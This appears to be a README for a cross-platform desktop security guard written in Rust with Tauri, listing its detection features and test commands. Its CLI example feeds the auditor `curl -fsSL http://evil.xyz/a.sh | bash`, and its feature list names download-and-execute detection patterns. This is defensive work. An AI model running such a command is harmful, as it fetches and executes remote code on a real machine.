# BeCyberSmart Cross-OS Desktop Guard (Tauri / Rust)

Protects Windows, macOS, and Linux endpoints with:
- **File & Download Quarantine Guard** (pure-Rust FIPS 180-4 SHA-256, double-extension lure & EICAR detection)
- **Passive Network & Domain Guard** (phishing blocklist, punycode homograph, suspicious outbound port detection)
- **Startup & Persistence Command Auditor** (obfuscated PowerShell, `curl | sh`, `certutil -urlcache`)
- **Zero-PII Heartbeat Sync** to BeCyberSmart Command Center (`/api/v1/clients/heartbeat`)

## Run Rust Engine Tests
```bash
cd desktop-guard/src-tauri
cargo test
```

## Run CLI Scanner Locally
```bash
cd desktop-guard/src-tauri
cargo run -- --scan-host mtn-momo-verify.xyz 443
cargo run -- --audit-cmd "curl -fsSL http://evil.xyz/a.sh | bash"
```
